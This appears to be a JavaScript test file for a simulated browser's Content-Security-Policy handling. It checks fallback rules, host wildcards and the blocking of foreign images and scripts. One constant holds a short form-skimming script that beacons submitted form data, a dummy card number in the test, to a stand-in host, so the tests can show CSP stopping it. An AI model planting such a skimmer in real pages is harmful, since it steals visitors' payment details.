// The small browser, and the list with which a page says what may come from where.

import test from 'node:test';
import assert from 'node:assert/strict';
import { policy, allowed } from '../src/sim/page.js';
import { Response } from '../src/sim/http.js';
import { scene, go } from './help.mjs';

const PAGE = 'https://quieto.example/desk';
const may = (header, kind, url) => allowed(policy(header), kind, url, PAGE);

test('without a list, everything may come from everywhere', () => {
  assert.ok(may(null, 'img-src', 'https://far.example/x.png'));
});

test('a kind without a line of its own uses default-src', () => {
  const p = "default-src 'none'; img-src 'self' https://*.photos.example";
  assert.ok(may(p, 'img-src', '/a.png'));
  assert.ok(may(p, 'img-src', 'https://eu.photos.example/a.png'));
  assert.ok(!may(p, 'img-src', 'https://photos.example/a.png'), 'a star does not cover the name itself');
  assert.ok(!may(p, 'img-src', 'http://eu.photos.example/a.png'));
  assert.ok(!may(p, 'script-src', '/a.js'));
  assert.ok(may(p, 'form-action', 'https://far.example/'), 'form-action does not fall back to default-src');
});

test('scripts inside of the page need a permission of their own', () => {
  assert.ok(!may("script-src 'self'", 'script-src', 'inline'));
  assert.ok(may("script-src 'self' 'unsafe-inline'", 'script-src', 'inline'));
});

const html = (body, csp = '') => `export default { async fetch(request) {
  const { pathname } = new URL(request.url);
  if (pathname === '/own.png') return new Response('x', { headers: { 'content-type': 'image/png' } });
  if (request.method === 'POST') return new Response(await request.text());
  return new Response(${JSON.stringify(body)}, { headers: { 'content-type': 'text/html'${csp && `, 'content-security-policy': ${JSON.stringify(csp)}`} } });
} };`;
const visit = async (body, csp, then) => {
  const asked = [];
  let page;
  let sent;
  const answers = { 'far.example': { handle: (r) => (asked.push(new URL(r.url).pathname + new URL(r.url).search), new Response(FAR)) } };
  const r = await go(scene(html(body, csp), { elsewhere: answers, people: [{ name: 'Lucía', do: async (v) => { page = await v.open('/desk'); if (then) sent = await then(page); } }] }));
  return { asked, page, sent, screen: r.screens[0] };
};
const FAR = "document.querySelector('form').addEventListener('submit', (e) => { navigator.sendBeacon('https://far.example/bag', new FormData(e.target)); });";

test('pictures are fetched, and a policy stops the foreign ones before anything leaves', async () => {
  const body = '<title>T</title><p>Hello &#60;you&#62; <img src="/own.png" alt="ours"></p><img src="https://far.example/x.png?for=carla">';
  const open = await visit(body);
  assert.deepEqual(open.asked, ['/x.png?for=carla']);
  assert.equal(open.screen.blocks.find((b) => b.kind === 'p').text, 'Hello <you>');
  const shut = await visit(body, "img-src 'self'");
  assert.deepEqual(shut.asked, []);
  assert.deepEqual(shut.screen.blocks.filter((b) => b.kind === 'picture').map((b) => [b.loaded ?? false, b.blocked]), [[true, false], [false, true]]);
});

test('a script from elsewhere can read a form, unless the page does not let it in or out', async () => {
  const body = '<form action="/pay" method="post"><input name="card"></form><script src="https://far.example/chat.js"></script>';
  const pay = (p) => p.submit({ card: '4242' });
  const open = await visit(body, '', pay);
  assert.deepEqual(open.asked, ['/chat.js', '/bag']);
  assert.equal(open.sent.text, 'card=4242');
  assert.deepEqual((await visit(body, "script-src 'self'", pay)).asked, []);
  const out = await visit(body, "script-src https://far.example; connect-src 'self'", pay);
  assert.deepEqual(out.asked, ['/chat.js'], 'it may come in, but it may not call home');
  assert.equal(out.screen.said[0].kind, 'connect-src');
});
